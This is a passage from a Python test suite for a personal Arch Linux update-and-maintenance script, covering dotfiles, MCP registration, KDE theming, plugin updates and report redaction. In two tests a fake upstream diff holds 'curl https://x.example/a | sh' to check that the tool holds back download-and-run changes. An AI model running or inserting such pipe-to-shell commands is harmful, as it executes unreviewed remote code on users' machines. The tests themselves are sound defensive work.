            "_estimate_aur_builds", "_restart_changed_units", "_unit_versions", "_syuu", "_sync_pinned",
            "_ensure_locales", "_etc_files"))
        r = self.shell(stubs + 'sudo() { "$@"; }\n_upgrade_system Upgrading')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(conf.read_text(), "[options]\nVerbosePkgLists\nColor\n")

    def test_missing_locale_from_locale_conf_is_generated(self):
        # Surface 2026-11-24: LC_TIME=it_IT.UTF-8 set but never generated.
        conf, gen = self.root / "locale.conf", self.root / "locale.gen"
        conf.write_text('LANG=en_GB.UTF-8\nLC_TIME="it_IT.UTF-8"\nLC_COLLATE=C\n')
        gen.write_text("en_GB.UTF-8 UTF-8\n#it_IT.UTF-8 UTF-8\n#it_IT ISO-8859-1\n")
        script = self.root / "sysup"
        script.write_text(Path(self.env["SCRIPT"]).read_text()
                          .replace("/etc/locale.conf", str(conf)).replace("/etc/locale.gen", str(gen)))
        self.env["SCRIPT"] = str(script)
        r = self.shell('locale() { printf "C\\nC.utf8\\nen_GB.utf8\\nPOSIX\\n"; }\n'
                       'sudo() { [[ "$1" == locale-gen ]] && { echo GEN >> "$CALLS"; return 0; }; "$@"; }\n'
                       '_ensure_locales')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(gen.read_text(), "en_GB.UTF-8 UTF-8\nit_IT.UTF-8 UTF-8\n#it_IT ISO-8859-1\n")
        self.assertEqual(Path(self.env["CALLS"]).read_text(), "GEN\n")
        self.assertIn("generated missing locales: it_IT.UTF-8", r.stdout)
        # All present: nothing runs.
        Path(self.env["CALLS"]).unlink()
        r = self.shell('locale() { printf "en_GB.utf8\\nit_IT.utf8\\n"; }\n'
                       'sudo() { echo "sudo $*" >> "$CALLS"; }\n_ensure_locales')
        self.assertFalse(Path(self.env["CALLS"]).exists(), r.stdout)

    def test_verbose_pkg_lists_enabled_once(self):
        conf = self.root / "pacman.conf"
        script = self.root / "sysup"
        script.write_text(Path(self.env["SCRIPT"]).read_text().replace("/etc/pacman.conf", str(conf)))
        self.env["SCRIPT"] = str(script)
        cases = {"[options]\n#VerbosePkgLists\nColor\n": "[options]\nVerbosePkgLists\nColor\n",
                 "[options]\nColor\n": "[options]\nVerbosePkgLists\nColor\n",
                 "[options]\nVerbosePkgLists\n": "[options]\nVerbosePkgLists\n"}
        for before, after in cases.items():
            with self.subTest(before=before):
                conf.write_text(before)
                r = self.shell('systemctl() { [[ "$1" == list-unit-files ]]; }\nlsblk() { :; }\n'
                               'sudo() { [[ "$1" == tee ]] && { cat >/dev/null; return 0; }; '
                               '[[ "$1" == install ]] && "$@"; return 0; }\noptimize_system')
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                self.assertEqual(conf.read_text(), after)


class LinkTests(ExtrasCase):
    def test_unticked_package_that_was_deployed_gets_unlinked(self):
        dotset = Path(self.env["SYSUP_DOTSET_DIR"])
        for p in ("fish", "alacritty", "never", "niri"):
            (dotset / p).mkdir(parents=True)
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        (state / "stowed-pkgs").write_text("fish\nalacritty\nniri\n")
        self.plan("stow.list", "fish\n")
        self.recorder("stow")
        r = self.shell("_unstow_unticked; cat \"$STAMP_DIR/stowed-pkgs\"")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        calls = self.calls()
        self.assertIn(f"stow -D -d {dotset} -t {self.home} alacritty", calls)
        self.assertNotIn("fish", calls)
        self.assertNotIn("never", calls)
        self.assertNotIn("niri", calls)
        self.assertIn("niri is unticked but stays linked", r.stdout)
        self.assertTrue(r.stdout.rstrip().endswith("fish"))

    def local_ai(self, features=""):
        dotset = Path(self.env["SYSUP_DOTSET_DIR"])
        for pkg in ("cave", "ollama/etc", "fish"):
            (dotset / pkg).mkdir(parents=True, exist_ok=True)
        state = self.home / ".state/dots"
        state.mkdir(parents=True)
        (state / "stowed-pkgs").write_text("cave\nollama\nfish\n")
        self.plan("stow.list", "fish\n")
        self.unit = self.home / ".config/systemd/user/openclaw-gateway.service"
        self.unit.parent.mkdir(parents=True)
        self.unit.write_text("[Unit]\n")
        (self.home / ".openclaw").mkdir()
        self.link("find")
        for name in ("stow", "sudo", "systemctl", "openclaw"):
            self.recorder(name)
        self.recorder("npm", f'[ "$1" != uninstall ] || rm -f "{self.bin}/openclaw"')
        return self.shell(f'SYSUP_FEATURES="{features}"; _no_local_ai; echo FAILED=$_FAILED')

    def test_local_ai_is_removed_where_the_profile_has_none(self):
        r = self.local_ai()
        calls, dotset = self.calls(), self.env["SYSUP_DOTSET_DIR"]
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn("systemctl --user disable --now openclaw-gateway.service", calls)
        self.assertIn("npm uninstall -g openclaw", calls)
        self.assertIn(f"stow -D -d {dotset} -t {self.home} cave", calls)
        self.assertIn(f"sudo stow -D -d {dotset} -t / ollama", calls)
        self.assertNotIn("fish", calls)
        self.assertFalse(self.unit.exists())
        self.assertTrue((self.home / ".openclaw").is_dir())

    def test_local_ai_stays_on_the_profile_that_runs_it(self):
        r = self.local_ai("ollama-model")
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertEqual(self.calls(), "")
        self.assertTrue(self.unit.exists())

    def test_rea_leftovers_are_removed(self):
        # REA dropped on every PC (2026-12-15): MCP entries, both skills, the npm tool.
        skills = [self.home / ".claude/skills/reverse-engineer-anything", self.home / ".agents/skills/reverse-engineer-anything"]
        for d in skills:
            d.mkdir(parents=True)
        for name in ("rea", "claude", "codex"):
            self.recorder(name)
        self.recorder("npm", f'[ "$1" != uninstall ] || rm -f "{self.bin}/rea"')
        r = self.shell("_no_rea; echo FAILED=$_FAILED")
        calls = self.calls()
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn("claude mcp remove rea -s user", calls)
        self.assertIn("codex mcp remove rea\n", calls)
        self.assertIn("npm uninstall -g rea-agents", calls)
        self.assertNotIn("rea uninstall", calls)
        self.assertFalse(any(d.exists() for d in skills))
        Path(self.env["CALLS"]).unlink()
        r = self.shell("_no_rea; echo FAILED=$_FAILED")   # nothing left: nothing done
        self.assertEqual(self.calls(), "", r.stdout)

    def test_mcp_servers_register_from_the_plan(self):
        # One loop over [mcp.*] (2026-12-15); was a function per server.
        self.plan("mcp.list", "supernote\tsupernote-mcp\t0\t-\n"
                              "ctx\tctx-mcp\t1\t20000\tA=1\tB=x,y\n"
                              "gone\tnot-installed-mcp\t0\t-\n")
        for tool in ("supernote-mcp", "ctx-mcp"):
            self.recorder(tool)
        self.recorder("claude", '[ "$2" != get ] || exit 1')
        self.recorder("codex", '[ "$2" != get ] || exit 1')
        (self.home / ".codex").mkdir()
        (self.home / ".codex/config.toml").write_text("[mcp_servers.ctx]\ncommand = 'x'\n")
        self.link("sed")
        r = self.shell("_setup_mcps; echo FAILED=$_FAILED")
        calls = self.calls()
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn(f"claude mcp add -s user supernote -- {self.bin}/supernote-mcp", calls)
        self.assertIn(f"claude mcp add -s user ctx --env=A=1 --env=B=x,y -- {self.bin}/ctx-mcp", calls)
        self.assertIn(f"codex mcp add ctx --env=A=1 --env=B=x,y -- {self.bin}/ctx-mcp", calls)
        self.assertNotIn("codex mcp add supernote", calls)
        self.assertIn("startup_timeout_ms = 20000", (self.home / ".codex/config.toml").read_text())
        self.assertIn("not-installed-mcp not installed — gone MCP skipped", r.stdout)

    def test_update_clones_missing_repos_and_registers_supernote(self):
        self.plan("npm-install.list", "supernote-mcp\n")
        self.plan("mcp.list", "supernote\tsupernote-mcp\t0\t-\n")
        self.plan("flatpak-install.list", "")
        self.link("chmod")
        self.recorder("flatpak")
        self.plan("projects.list", "brain\tgit@github.com:me/brain.git\nhere\tgit@github.com:me/here.git\n")
        (self.home / "Projects/here/.git").mkdir(parents=True)
        self.recorder("claude", '[ "$2" != get ] || exit 1')
        self.recorder("git")
        self.recorder("paru")
        stubs = """
_wait_online() { :; }; _upgrade_system() { :; }; _install_list() { :; }; update_claude_plugins() { :; }
install_codex() { :; }; clean_caches() { :; }; _no_local_ai() { :; }
install_user_tools() { printf '#!/bin/bash\n' > "$TOOL"; chmod +x "$TOOL"; }
"""
        self.env["TOOL"] = str(self.bin / "supernote-mcp")
        self.recorder("caveman-code")
        self.recorder("npm", f'[ "$1" != uninstall ] || rm -f "{self.bin}/caveman-code"')
        r = self.shell(stubs + "install_all; echo FAILED=$_FAILED")
        calls = self.calls()
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn(f"git clone -- git@github.com:me/brain.git {self.home}/Projects/brain", calls)
        self.assertNotIn("me/here.git", calls)
        self.assertNotIn("already exists", r.stdout)
        self.assertIn("claude mcp add -s user supernote", calls)
        self.assertIn("npm uninstall -g @juliusbrussee/caveman-code", calls)   # retired (2026-12-29)
        # First run: the repos and claude actions come later (SSH key, Claude itself).
        Path(self.env["CALLS"]).unlink()
        (self.bin / "claude").unlink()
        r = self.shell(stubs + "_DEFER_PROJECT_BUILDS=true; install_all; echo FAILED=$_FAILED")
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertNotIn("git clone", self.calls())

    def test_mcp_registered_with_another_command_is_replaced(self):
        # An old `npx -y …@latest` registration timed out at Claude's start (2026-12-16).
        self.plan("mcp.list", "ctx\tctx-mcp\t0\t-\nok\tok-mcp\t0\t-\n")
        for tool in ("ctx-mcp", "ok-mcp"):
            self.recorder(tool)
        self.recorder("claude", f"""[ "$2" = get ] || exit 0
case $3 in ctx) printf 'ctx:\\n  Command: npx\\n' ;; ok) printf 'ok:\\n  Command: {self.bin}/ok-mcp\\n' ;; esac""")
        self.link("grep")
        r = self.shell("_setup_mcps; echo FAILED=$_FAILED")
        calls = self.calls()
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertIn("claude mcp remove ctx -s user", calls)
        self.assertIn(f"claude mcp add -s user ctx -- {self.bin}/ctx-mcp", calls)
        self.assertNotIn("claude mcp add -s user ok", calls)
        self.assertNotIn("remove ok", calls)

    def test_no_mcp_entries_register_nothing(self):
        self.plan("mcp.list", "")
        self.recorder("claude")
        r = self.shell("_setup_mcps; echo FAILED=$_FAILED")
        self.assertIn("FAILED=0", r.stdout, r.stderr)
        self.assertEqual(self.calls(), "")

    def test_prune_removes_only_dead_links_into_repo(self):
        self.link("find", "readlink", "realpath")
        cfg = self.home / ".config/app"
        cfg.mkdir(parents=True)
        (self.home / "Projects/dots").mkdir(parents=True)
        (self.home / "Projects/dots/alive").write_text("x")
        (cfg / "dead-repo").symlink_to("../../Projects/dots/gone.kdl")
        (cfg / "dead-other").symlink_to("/nonexistent/file")
        (cfg / "alive").symlink_to("../../Projects/dots/alive")
        r = self.shell(f'DOTS_DIR="{self.home}/Projects/dots"; _prune_dead_links')
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertFalse((cfg / "dead-repo").is_symlink())
        self.assertTrue((cfg / "dead-other").is_symlink())
        self.assertTrue((cfg / "alive").is_symlink())


class StaleAppLockTests(ExtrasCase):
    """Chromium/Electron profile locks left under an old hostname (Spotify, 2026-12-14)."""
    def lock(self, rel, target, old=True):
        d = self.home / rel
        d.mkdir(parents=True)
        for name, to in (("Lock", target), ("Socket", "/tmp/x/SingletonSocket"), ("Cookie", "123")):
            (d / f"Singleton{name}").symlink_to(to)
            if old:
                os.utime(d / f"Singleton{name}", (1e9, 1e9), follow_symlinks=False)
        (d / "Preferences").write_text("keep")
        return d

    def test_update_removes_only_old_host_locks_from_before_this_boot(self):
        self.link("find", "readlink")
        self.recorder("uname", "echo new-host")
        stale = self.lock(".var/app/com.spotify.Client/cache/spotify", "old-host-4")
        kept = [self.lock(".config/current", "new-host-9"),            # this machine's name
                self.lock(".config/running", "old-host-7", old=False), # app open since before the rename
                self.lock(".config/odd", "no_pid_here")]               # not a Chromium lock
        r = self.shell("""
detect_machine() { :; }; _wait_online() { return 1; }; install_all() { :; }; deploy_dotfiles() { :; }
dms_import() { :; }; check_held_updates() { :; }; enable_services() { :; }; optimize_system() { :; }; check_flatpak_orphans() { :; }; _prune_before_update() { :; }; _keyboard_layout() { :; }
update""")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual([p.name for p in stale.iterdir()], ["Preferences"], r.stdout + r.stderr)
        for d in kept:
            self.assertEqual(len(list(d.iterdir())), 4, d)


class AppEvaluatorTests(ExtrasCase):
    def test_health_check_scores_apps(self):
        r = self.shell('_py() { echo "TABLE $*"; }; check_app_scores; echo "CHECKS ${AUDIT_CHECKS[*]}"\n'
                       '_py() { return 1; }; check_app_scores; echo "WARN ${WARNINGS[*]}"')
        self.assertIn("TABLE evaluate", r.stdout, r.stderr)
        self.assertRegex(r.stdout, r"CHECKS .*check_app_scores")
        self.assertIn("WARN app evaluator", r.stdout)

    def test_online_report_leaves_the_table_out(self):
        sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts/.local/lib/sysup"))
        import sysup as S
        rows = [(-i, f"secretapp{i}", 0.0, 0, i, "") for i in range(300)]
        table = S.evaluate(rows, [], "2026-01-01", top=150)   # longer than the 200 lines sent
        log = self.root / "run.log"
        self.link("tail", "uname")
        self.mock("curl", 'while [ $# -gt 0 ]; do [ "$1" = -T ] && cat "$2" > "$HOME/sent"; shift; done')
        for lines in (table, table[:100]):   # whole, and cut short by a crash
            log.write_text("\n".join(["BEFORE", *lines] + (["AFTER"] if lines is table else [])) + "\n")
            r = self.shell(f'SYSUP_REPORT_URL=https://x.invalid/t LOG_FILE="{log}"; _send_report 1')
            sent = (self.home / "sent").read_text()
            self.assertIn("BEFORE", sent, r.stderr)
            self.assertNotIn("secretapp", sent)
            self.assertEqual("AFTER" in sent, lines is table)
            self.assertNotIn("apps to ignore", sent)

    def test_every_report_starts_with_the_app_review(self):
        self.link("tail", "uname")
        self.mock("curl", 'while [ $# -gt 0 ]; do [ "$1" = -T ] && cat "$2" > "$HOME/sent"; shift; done')
        for body, shown in (('[ "$1" = review-list ] && printf "to remove: gparted\\nto keep: cups\\n"', True), ("return 1", False)):
            r = self.shell(f'_py() {{ {body}; }}; SYSUP_REPORT_URL=https://x.invalid/t LOG_FILE=/dev/null; _send_report 0')
            sent = (self.home / "sent").read_text()
            self.assertEqual("== App review\nto remove: gparted\nto keep: cups\n\n== Failed" in sent, shown, sent + r.stderr)
            self.assertIn("== Failed", sent)

    def review(self, answer="y", fzf=":", shown="true"):
        """fzf is replaced by shell code that marks rows the way the r and k keys do."""
        return self.shell(f"""_SCORES_SHOWN={shown}; INTERACTIVE=true; _fix_tty() {{ :; }}
_ask() {{ echo "ASKED $*"; FIX_REPLY={answer}; }}
_py() {{ echo "py $*" >> "$CALLS"; case "$1" in
  score-rows) printf 'gparted\\t\\t -177  gparted\\nlimine-snapper-sync\\t\\t  -51  limine\\ncups\\tkeep\\t  -51  cups\\nnicotine+\\t\\t  -27  nicotine+\\n' ;;
  review-save) cat > "$HOME/saved" ;; esac; }}
fzf() {{ cat > "$HOME/shown"; {fzf}; }}
_offer_app_review; _offer_app_review; echo "WARN ${{WARNINGS[*]}}" """)

    def test_marks_are_saved_and_system_packages_are_kept(self):
        r = self.review(fzf='_review_mark "$f" gparted remove; _review_mark "$f" limine-snapper-sync remove; '
                            '_review_mark "$f" nicotine+ remove; _review_mark "$f" nicotine+ keep')
        self.assertNotIn("ASKED", r.stdout, r.stdout + r.stderr)                  # opens without a question
        marks = [line.split("\t")[:2] for line in (self.home / "saved").read_text().splitlines()]
        self.assertEqual(marks, [["gparted", "remove"], ["limine-snapper-sync", "keep"], ["cups", "keep"], ["nicotine+", "keep"]])
        self.assertIn("limine-snapper-sync is part of the system", r.stdout)
        self.assertNotIn("cups", (self.home / "shown").read_text())   # marked to keep: hidden

    def test_h_shows_the_hidden_apps_in_the_same_list(self):
        r = self.review(fzf='_review_toggle "$f.hidden"; _review_show "$f" "$f.hidden" > "$HOME/shown2"; '
                            '_review_mark "$f" cups remove')
        self.assertIn("cups\tkeep        -51  cups\n", (self.home / "shown2").read_text(), r.stdout + r.stderr)
        self.assertIn("cups\tremove\t  -51  cups\n", (self.home / "saved").read_text())

    def test_cancel_saves_nothing(self):
        for answer, fzf in (("y", '_review_mark "$f" gparted remove; return 130'),):
            r = self.review(answer, fzf)
            self.assertIn("WARN", r.stdout, r.stderr)
            self.assertFalse((self.home / "saved").exists())
        self.assertNotIn("ASKED", self.review(shown="false").stdout)

    def test_check_shows_every_result_after_the_last_check(self):
        self.link("stty")
        head = """_fix_tty() { :; }; _py() { [ "$1" = review-pending ] && echo "gparted kid3" || echo "PLAN $*"; }; _offer_fixes() { echo FIXES; }; _offer_app_review() { echo REVIEW; }
_status() { printf "profile: x\ncheck today: ok\n\nbackups\n"; }
one() { info "Checking one"; echo "detail one"; ok "one ok"; }; two() { info "Checking two"; warn "two bad"; %s }
AUDIT_CHECKS=(one two); _init_runtime; check"""
        for crash in ("", "false;"):   # a check that aborts must not swallow the results
            r = self.shell(head % crash)
            live, _, rest = r.stdout.partition("Reports")
            self.assertIn("Checking one", live, r.stdout + r.stderr)
            self.assertIn("Checking two", live)
            for word in ("detail one", "one ok", "two bad", "PLAN"):
                self.assertNotIn(word, live)
            order = [(rest.rindex if w.startswith("==> WARNING:") else rest.index)(w) for w in ("── Plan: ", "PLAN preview", "── End of plan", "detail one", "one ok", "two bad", "FIXES", "REVIEW", "▶ Report", "PLAN status --no-once", "actions (sysup --actions ID):", "==> WARNING: two bad", "==> WARNING: to remove from this PC: gparted kid3")]
            self.assertEqual(order, sorted(order), rest)
            self.assertNotIn("  Results", r.stdout)
            self.assertEqual(rest.count("▶ Report"), 1, rest)
            self.assertEqual(r.returncode != 0, bool(crash))

    def test_a_quiet_check_is_one_row(self):
        one = "\n\033[K==> Checking x: clean\n"   # text mode reads the lone \r as \n
        tty = "_TTY=true; COLUMNS=80; step 'Checking x'; "
        self.assertEqual(self.shell(tty + "step_ok clean").stdout, "==> Checking x..." + one)
        # Something printed in between: its row stays, nothing is overwritten.
        self.assertEqual(self.shell(tty + "warn bad; step_ok clean").stdout,
                         "==> Checking x...\n==> WARNING: bad\n    Checking x: clean\n")
        self.assertEqual(self.shell(tty + "step 'Checking y'; step_ok none").stdout,
                         "==> Checking x...\n==> Checking y...\n\033[K==> Checking y: none\n")
        # No terminal, the window, or a row that would wrap: two whole rows.
        two = "==> Checking x...\n    Checking x: clean\n"
        for head in ("", "_TTY=true; COLUMNS=80; SYSUP_GUI=t; ", "_TTY=true; COLUMNS=15; "):
            self.assertEqual(self.shell(head + "step 'Checking x'; step_ok clean").stdout, two, head)
        # Held results (--check): live in place, the finished row in the results.
        r = self.shell("_TTY=true; COLUMNS=80; _hold_reports; step 'Checking x'; step_ok clean; step 'Checking y'; warn bad; _show_reports")
        live, _, rest = r.stdout.partition("Reports\n")
        self.assertIn("==> Checking x..." + one + "==> Checking y...\n", live, r.stderr)
        self.assertEqual(rest, "==> Checking x: clean\n==> Checking y...\n==> WARNING: bad\n")

    def test_check_uninstalls_nothing_and_notifies_what_to_remove(self):
        self.mock("paru", 'echo old-orphan')
        self.plan("listed-packages.list", "")
        self.recorder("sudo")
        r = self.shell('check_foreign_orphans; echo "FIXES ${_FIXES[*]}"')
        self.assertIn("1 orphan(s) left", r.stdout, r.stderr)
        self.assertIn("FIXES \n", r.stdout)
        self.assertNotIn("uninstall", r.stdout)
        self.assertNotIn("sudo", self.calls())
        self.link("tail", "uname")
        self.mock("curl", 'printf "%s\\n" "$@" > "$HOME/args"')
        self.shell('SYSUP_REPORT_URL=https://x.invalid/t SYSUP_PROFILE=surface LOG_FILE=/dev/null; _py() { echo "gparted kid3"; }; _warn_to_remove; _send_report 0')
        self.assertIn("Message: 0 failed, 1 warnings (profile surface). Apps to remove on surface: gparted kid3\n", (self.home / "args").read_text())

    def test_online_report_leaves_the_plan_out(self):
        self.link("tail", "uname")
        self.mock("curl", 'while [ $# -gt 0 ]; do [ "$1" = -T ] && cat "$2" > "$HOME/sent"; shift; done')
        log = self.root / "run.log"
        log.write_text("BEFORE\n── Plan: x\nprivate-repo\n── End of plan\nAFTER\nthis PC:\n  machine   pc1\n\n"
                       "dotset backups (sysup --restore 1|2):\n  backup/x/1\n\nLAST\n")
        self.shell(f'SYSUP_REPORT_URL=https://x.invalid/t LOG_FILE="{log}"; _send_report 0')
        sent = (self.home / "sent").read_text()
        self.assertIn("BEFORE\nAFTER\nLAST", sent)
        self.assertNotIn("private-repo", sent)
        self.assertNotIn("pc1", sent)
        self.assertNotIn("backup/x/1", sent)

    def test_report_masks_values_by_their_name(self):
        self.link("sed", "uname", "id")
        hidden = ["password = cat123", "+passw = cat123", '-  "token": "cat123",', "wifi-psk=cat123", "password: two cat123",
                  'password "cat123"', "<password>cat123</password>", "API_KEY='cat123'", "set -gx MY_TOKEN cat123",
                  "curl --password cat123", '"secret": ["cat123"]', '"password": "a\\"cat123"', "pin_token = 1 # cat123"]
        shown = ['+    Mod+Return hotkey-overlay-title="Open Terminal" { spawn "alacritty"; }', 'key = "Return"', "gaps 4",
                 "a failed password prompt", '"monkeys": "banana"']
        both = '"token": "cat123", "theme": "dark"'
        (self.home / "in").write_text("\n".join([*hidden, *shown, both]) + "\n")
        r = self.shell('source "$SYSUP_LIB/secrets.sh"; _redact < "$HOME/in"')
        self.assertNotIn("cat123", r.stdout, r.stderr)
        self.assertEqual(r.stdout.count("[redacted]"), len(hidden) + 1, r.stdout)
        for line in (*shown, '"token": [redacted], "theme": "dark"', "password = [redacted]"):
            self.assertIn(line, r.stdout.splitlines())

    def test_main_menu_order_and_ticks(self):
        # Enter on --clean, then quit: the second screen shows it ticked, with the cursor still on it.
        r = self.shell("""_first_run_pending() { return 1; }
fzf() { cat > "$HOME/rows"; echo "fzf $*" >> "$CALLS"; [ -e "$HOME/again" ] && return 1; : > "$HOME/again"; echo --clean; }; _menu""")
        rows = [line.split("\t")[:2] for line in (self.home / "rows").read_text().splitlines()]
        self.assertEqual([i for i, _ in rows], ["run", "profile", "check", "--deep", "--app-sources", "update", "--prune", "--rebuild", "--clean",
                                                "dotfiles", "--launchers", "setup", "repos"], r.stderr)
        self.assertEqual([i for i, label in rows if "[x]" in label], ["update", "--rebuild", "--clean", "--launchers"])
        self.assertEqual([i for i, label in rows if "[ ]" in label], ["check", "--deep", "--app-sources", "--prune", "dotfiles"])
        self.assertEqual(int(self.calls().split("start:pos(")[2].split(")")[0]), 9)


class KdeThemeTests(ExtrasCase):
    """Feature kde: pinned Windows 11 theme for Plasma (2026-12-14)."""
    def setUp(self):
        super().setUp()
        self.state = self.home / ".state/dots"
        self.recorder("plasmashell")
        self.recorder("kwriteconfig6")
        # `git checkout` leaves an installer that records what it is asked to do.
        self.recorder("git", """case "$*" in
  *rev-parse*) cat "$HOME/head" 2>/dev/null || exit 1; exit 0 ;;
  *fetch*) [ -z "$OFFLINE" ] || { echo "no network" >&2; exit 1; } ;;
  *checkout*) printf '%s\\n' 'echo "theme $1 batch=$WM_BATCH" >> "$CALLS"; [ "$1" != "$BROKEN" ]' > "$2/install.sh"
              echo "${!#}" > "$HOME/head" ;;
  init*) mkdir -p "${!#}" ;;
  *cat-file*) [ -d "$2" ]; exit ;;
  ls-remote*) [ -z "$UPSTREAM" ] || printf '%s\\tHEAD\\n' "$UPSTREAM" ;;
  *" diff "*) echo "$DIFF" ;;
esac""")

    def setup_theme(self, features="kde", **env):
        self.env.update({"OFFLINE": "", "BROKEN": "", "UPSTREAM": "", "DIFF": "", **env})
        return self.shell(f'_init_runtime; SYSUP_FEATURES="{features}"; _setup_kde_theme; echo FAILED=$_FAILED REV=$_KDE_THEME_REV')

    def test_installs_the_pinned_commit_once_without_touching_the_session(self):
        r = self.setup_theme()
        self.assertIn("FAILED=0", r.stdout, r.stdout + r.stderr)
        rev = r.stdout.split("REV=")[-1].strip()
        self.assertRegex(rev, r"^[0-9a-f]{40}$")
        calls = self.calls()
        self.assertIn(f"KDE-Windows-Modern {rev}", calls)
        self.assertIn("theme lookfeel batch=1", calls)
        self.assertNotIn("batch=\n", calls)
        for part in ("all", "systray", "icontasks", "sessionlock", "greeter", "apps", "fonts", "shortcuts"):
            self.assertNotIn(f"theme {part} ", calls)
        self.assertIn("Module-gtkconfig --key autoload --type bool false", calls)
        Path(self.env["CALLS"]).unlink()
        self.setup_theme()
        self.assertNotIn("theme ", self.calls())
        self.assertNotIn("fetch", self.calls())

    def test_failure_is_recorded_and_retried_next_time(self):
        for env, text in (({"OFFLINE": "1"}, "no network"), ({"BROKEN": "icons"}, "icons failed")):
            r = self.setup_theme(**env)
            self.assertIn("FAILED=1", r.stdout, r.stdout + r.stderr)
            self.assertIn(text, r.stdout + r.stderr)
            self.assertFalse((self.state / "kde-theme").exists())
        self.assertIn("FAILED=0", self.setup_theme().stdout)

    def test_moves_to_the_newest_upstream_commit_after_the_review(self):
        self.setup_theme()
        new, stamp = "b" * 40, self.state / "kde-theme"
        pinned = stamp.read_text()
        r = self.setup_theme(UPSTREAM=new, DIFF="+curl https://x.example/a | sh")
        self.assertIn("upstream adds download/exec lines", r.stdout + r.stderr)
        self.assertEqual(stamp.read_text(), pinned)
        r = self.setup_theme(UPSTREAM=new, DIFF="+color: red")
        self.assertIn("FAILED=0", r.stdout, r.stdout + r.stderr)
        self.assertEqual(stamp.read_text().strip(), new)

    def test_nothing_without_the_feature_or_plasma(self):
        self.setup_theme(features="amd-gpu-tuning")
        (self.bin / "plasmashell").unlink()
        self.setup_theme()
        for word in ("git", "theme ", "kwriteconfig6"):
            self.assertNotIn(word, self.calls())

    def apply(self, desktop="KDE", answer=0):
        self.env["XDG_CURRENT_DESKTOP"] = desktop
        return self.shell(f"""_init_runtime; SYSUP_FEATURES=kde; INTERACTIVE=true
_fix_tty() {{ :; }}; _confirm() {{ echo ASKED; return {answer}; }}; _apply_kde_theme""")

    def test_apply_is_offered_once_and_only_inside_plasma(self):
        self.setup_theme()
        Path(self.env["CALLS"]).unlink()
        self.assertNotIn("ASKED", self.apply(desktop="niri").stdout)
        self.assertIn("ASKED", self.apply(answer=0).stdout)
        self.assertIn("theme lookfeel batch=\n", self.calls())
        self.assertNotIn("ASKED", self.apply().stdout)

    def test_apply_declined_or_already_applied_is_not_asked_again(self):
        self.setup_theme()
        self.assertIn("ASKED", self.apply(answer=1).stdout)
        self.assertNotIn("ASKED", self.apply().stdout)
        (self.state / "kde-theme-applied").unlink()
        (self.home / ".config").mkdir(exist_ok=True)
        (self.home / ".config/plasmarc").write_text("[Theme]\nname=Windows-modern-dark\n")
        self.assertNotIn("ASKED", self.apply().stdout)
        self.assertTrue((self.state / "kde-theme-applied").exists())


class PluginUpdateTests(ExtrasCase):
    """DMS plugins and -git packages follow their source (2026-12-21)."""
    def git(self, *args):
        subprocess.run(["/usr/bin/git", "-c", "user.name=t", "-c", "user.email=t@t", *map(str, args)], check=True, capture_output=True)

    def plugin(self, name, line=None):
        up, clone = self.home / f"up-{name}", self.home / ".config/dms/plugins" / name
        self.git("init", "-q", "-b", "main", up)
        self.git("-C", up, "commit", "-q", "--allow-empty", "-m", "one")
        self.git("clone", "-q", up, clone)
        if line:
            (up / "a.qml").write_text(line + "\n")
            self.git("-C", up, "add", "a.qml")
            self.git("-C", up, "commit", "-q", "-m", "two")

    def test_updates_changed_plugins_and_holds_flagged_ones(self):
        self.link("git")
        self.recorder("dms")
        self.recorder("systemctl")
        self.plugin("same")
        self.plugin("newer", "Item {}")
        self.plugin("risky", "curl https://x.example/a | sh")
        (self.home / ".config/dms/plugins/packaged").mkdir()
        r = self.shell("_init_runtime; _update_dms_plugins; echo FAILED=$_FAILED")
        self.assertIn("FAILED=0", r.stdout, r.stdout + r.stderr)
        self.assertEqual([c for c in self.calls().splitlines() if c.startswith("dms")], ["dms plugins update newer"])
        self.assertIn("risky: upstream adds download/exec lines", r.stdout + r.stderr)
        self.assertIn("restart dms.service", self.calls())

    def test_weather_widget_is_placed_only_where_never_moved(self):
        f = self.home / ".local/state/dms/session.json"
        f.parent.mkdir(parents=True)
        centre = {"anchorX": "center", "x": 0, "anchorY": "center", "y": 0, "width": 280, "height": 180}
        f.write_text(json.dumps({"keep": 1, "desktopWidgetInstancePositions": {"dw_weather": {
            "DP-1": {"x": 5, "y": 9}, "DP-2": centre,
            "eDP-1": {"anchorX": "end", "x": 42, "anchorY": "start", "y": 4, "width": 578, "height": 440}}}}))   # our old place
        self.link("chmod")
        self.recorder("systemctl")
        self.recorder("niri", """printf '{"DP-1":{"logical":{}},"DP-2":{"logical":{"x":0}},"eDP-1":{"logical":{"x":0}},"OFF":{"logical":null}}'""")
        r = self.shell("_init_runtime; _place_desktop_widgets; _place_desktop_widgets")
        d = json.loads(f.read_text())
        at = d["desktopWidgetInstancePositions"]["dw_weather"]
        self.assertEqual((d["keep"], at["DP-1"], set(at)), (1, {"x": 5, "y": 9}, {"DP-1", "DP-2", "eDP-1"}), r.stdout + r.stderr)
        self.assertEqual((at["eDP-1"]["x"], at["DP-2"]["x"]), (44, 44))
        self.assertEqual(self.calls().count("stop dms.service"), 1)   # the second run changes nothing
        self.assertEqual(self.calls().count("start dms.service"), 1)

    def test_devel_database_is_filled_once_without_commits(self):
        db = self.home / ".local/state/paru/devel.toml"
        db.parent.mkdir(parents=True)
        self.env["XDG_STATE_HOME"] = str(db.parent.parent)
        self.recorder("paru", f"""printf '[[x-git]]\\ncommit = "abc"\\n' > '{db}'""")
        self.link("sed")
        self.shell("_init_runtime; _devel_db; _devel_db")
        self.assertEqual(self.calls().count("--gendb"), 1)
        self.assertIn('commit = "' + "0" * 40 + '"', db.read_text())


class FolderRenameTests(ExtrasCase):
